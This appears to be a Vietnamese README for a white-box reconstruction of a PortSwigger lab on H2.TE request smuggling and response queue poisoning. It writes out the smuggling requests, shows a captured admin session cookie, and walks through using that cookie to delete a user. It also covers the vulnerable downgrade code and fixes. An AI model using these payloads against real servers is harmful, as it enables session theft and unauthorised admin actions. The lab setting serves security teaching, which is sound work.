# Lab: Response queue poisoning via H2.TE request smuggling (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python + HTTP/2 front-end thật + Docker)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** smuggle một request bằng `Transfer-Encoding: chunked` trên một request HTTP/2, **đầu độc hàng đợi phản hồi** (response queue poisoning), đánh cắp session cookie mới của admin, và xóa `carlos`.

Bản tái hiện thực hành, white-box: front-end là một **HTTP/2 server thật**
(hyper-h2) — nó giáng cấp (downgrade) request xuống HTTP/1.1 và forward header
`Transfer-Encoding: chunked` **nguyên văn**. Back-end dechunk body, nhưng các
byte bị smuggle nằm lại trong buffer và trở thành request kế tiếp trên cùng
một connection. Đó là desync TE kinh điển được thực hiện thông qua một request
HTTP/2.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Vai trò |
|---|---|---|
| `frontend` | Chỉ HTTP/2 (h2c) trên **:3800** | Giáng cấp H2→H1, TE được copy nguyên văn |
| `backend` | nội bộ (`backend:3001`) | admin `/admin`, `/admin/delete`, endpoint 404 `/x`, admin ghost login |

```bash
python tests/verify_h2te.py        # chuỗi đầy đủ (cần Python có gói `h2`)
docker compose logs -f backend
```

Script [`tests/verify_h2te.py`](tests/verify_h2te.py) tự động chạy đúng chuỗi 3
bước của solution chính thức (smuggle → bắt 302 của admin → xóa `carlos`).

---

## 2. Thử thách

HTTP/2 không có ngữ nghĩa `Transfer-Encoding` — các DATA frame phân định phần
thân (body) — nhưng một **header** `Transfer-Encoding: chunked` vẫn có thể được
đặt trên một request H2. Front-end này copy header đó xuống HTTP/1.1 và nối các
DATA frame vào làm phần thân:

```
POST /x HTTP/2
Host: academy.lvh.me:3800
Transfer-Encoding: chunked       ← copy nguyên văn

0                                ← (DATA frames) bộ kết thúc chunked
                                  (DATA) request kế bị smuggle

```

Sau khi giáng cấp (downgrade):

```
POST /x HTTP/1.1
Host: …
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: …

```

Back-end dechunk: phần thân kết thúc ở chunk `0`, `GET /x` bị smuggle nằm lại
trong buffer và được thực thi như **request kế tiếp** trên cùng một connection.
Vì vậy, cứ mỗi *request thứ hai* lại nhận một 404 cho request kia, và hàng đợi
phản hồi (response queue) giữ thêm một phản hồi — nơi 302 đăng nhập định kỳ của
admin (kèm `Set-Cookie` mới) rò rỉ vào. Cookie đó mở khóa `/admin`.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — xác nhận desync

```
POST /x HTTP/2
Host: academy.lvh.me:3800
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

(kết thúc request bị smuggle bằng `\r\n\r\n` sau header Host). Request của bạn
nhận 404 của chính nó; mọi *request thứ hai* cũng nhận 404 của `GET /x` bị
smuggle.

### Bước 2 — đầu độc hàng đợi phản hồi

Smuggle một request **hoàn chỉnh** trỏ tới endpoint không tồn tại (luôn 404):

```
POST /x HTTP/2
Host: academy.lvh.me:3800
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

```

Rồi chờ khoảng 5 giây và tiếp tục gửi `GET /x`. Phần lớn bạn sẽ nhận 404 của
chính mình; một phản hồi **302** nghĩa là bạn đã bắt được session cookie mới
sau đăng nhập của admin:

```
fetch #N: 302   Set-Cookie: session=admin-…
```

(Nếu nhận toàn 200 mà không bắt được 302 — gợi ý chính thức nói hãy gửi 10
request thường để reset connection rồi thử lại.)

### Bước 3 — dùng cookie

```
GET /admin HTTP/2
Cookie: session=admin-…
→ 200, admin panel

GET /admin/delete?username=carlos HTTP/2
Cookie: session=admin-…
→ 200 "carlos deleted!"
```

Reload `/` → banner solved.

Transcript thô ([evidence/raw-h2te-transcript.txt](evidence/raw-h2te-transcript.txt)):

```text
[1] POST /x (H2.TE: header chunked + 0-chunk + GET /x bị smuggle) -> 404 (request của mình; GET /x bị smuggle được xếp hàng làm request kế)
[2] fetch #1..#6: 404 ; fetch #7: 302  <- phản hồi admin bị xếp hàng rò rỉ ra!
    Set-Cookie: session=admin-26761201b23e8a9b; HttpOnly
[3] GET /admin (cookie bị đánh cắp) -> 200 (admin panel)
    GET /admin/delete?username=carlos -> 200 "carlos deleted!"
    GET / -> solved banner
```

---

## 4. White-box: code lỗ hổng trông thế nào

Toàn bộ trong [`frontend.py`](frontend.py) và [`backend.py`](backend.py) +
[`http_io.py`](http_io.py) dùng chung.

**TE được copy nguyên văn, DATA nối vào làm phần thân** (`frontend.py` →
`downgrade`):

```python
for name, value in h1:
    req += f"{name}: {value}\r\n"      # "transfer-encoding: chunked" được giữ nguyên
return req.encode("latin-1") + b"\r\n" + body   # DATA frames = phần thân H1
```

Back-end (`http_io.py` → `read_chunked`) dechunk và dừng lại ở chunk `0`;
request bị smuggle đang nằm trong buffer được parse ở lượt kế. Upstream dùng
chung + một-phản-hồi-mỗi-request (giống lab CRLF) biến phản hồi thừa thành một
chỗ rò rỉ trong hàng đợi (queue leak).

**Admin ghost** (`backend.py`): mô phỏng đăng nhập định kỳ của admin bằng cách
bơm một `302 Set-Cookie: session=admin-…` mới lên mọi upstream connection đang
hoạt động sau mỗi `ADMIN_INTERVAL` giây — chính phản hồi này được xếp vào hàng
đợi rồi bị bắt.

**Luồng dữ liệu tấn công:**

```
attacker (H2)
   │ POST /x  +  Transfer-Encoding: chunked
   │ DATA: "0\r\n\r\nGET /x HTTP/1.1\r\nHost: …\r\n\r\n"
   ▼
frontend downgrade → H1 request với TE:chunked + body
   ▼
backend dechunk tại "0" → GET /x thực thi như request kế (404, được xếp hàng)
   ▼  admin ghost 302 rơi vào cùng hàng đợi mỗi ~10s
attacker tiếp tục gửi GET /x → cuối cùng nhận được 302 + cookie admin
   ▼
GET /admin (cookie) → 200 → GET /admin/delete?username=carlos → solved
```

---

## 5. Ghi chú & trung thực

- **H2.TE là phiên bản HTTP/2 của desync TE.CL/TE.TE kinh điển** — sự mơ hồ về
  đóng khung (framing) được tái sinh thông qua bước giáng cấp (downgrade).
- hyper-h2 kiểm tra độ dài packet giống một stack chuẩn; bản build này vô hiệu
  hóa các hook theo dõi Content-Length để front-end hành xử đúng như lab thật
  ("giáng cấp request HTTP/2 kể cả khi chúng có độ dài mơ hồ").
- Admin được mô phỏng bằng bộ sinh 302 ghost; một H2 client connection mới cho
  bạn một upstream mới và trạng thái hàng đợi sạch.

---

## 6. Cách khắc phục

| Tầng | Hành vi lỗ hổng | Khắc phục |
|---|---|---|
| Downgrade | Header `Transfer-Encoding` sống sót vào H1 | chặn/bỏ qua các header H2 không có ý nghĩa trong H2 (bất nhất TE, CL) |
| Back-end | dechunk và để byte thừa trong buffer | đọc hoặc đóng body theo RFC 7230 §3.3.3 |
| Upstream | connection dùng chung, một-phản-hồi-mỗi-request | khớp phản hồi với request; đóng connection mơ hồ |
| Auth | cookie bearer dạng rõ mở khóa `/admin` | TLS, xoay vòng session, thời hạn ngắn nhất, cookie ràng buộc origin |

---

## 7. Checklist học tập

- [ ] Giải thích vì sao một header `Transfer-Encoding: chunked` trên H2 trở thành một request H1 chunked.
- [ ] Giải thích vì sao chunk `0` khiến request bị smuggle nằm lại trong buffer.
- [ ] Bắt 302 `Set-Cookie` của admin trên hàng đợi đã bị đầu độc.
- [ ] Truy cập `/admin` và xóa `carlos` bằng cookie bị đánh cắp.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../README.md). Nguồn: PortSwigger Web Security Academy — [Response queue poisoning via H2.TE request smuggling](https://portswigger.net/web-security/request-smuggling/http2/lab-h2-te-request-smuggling).*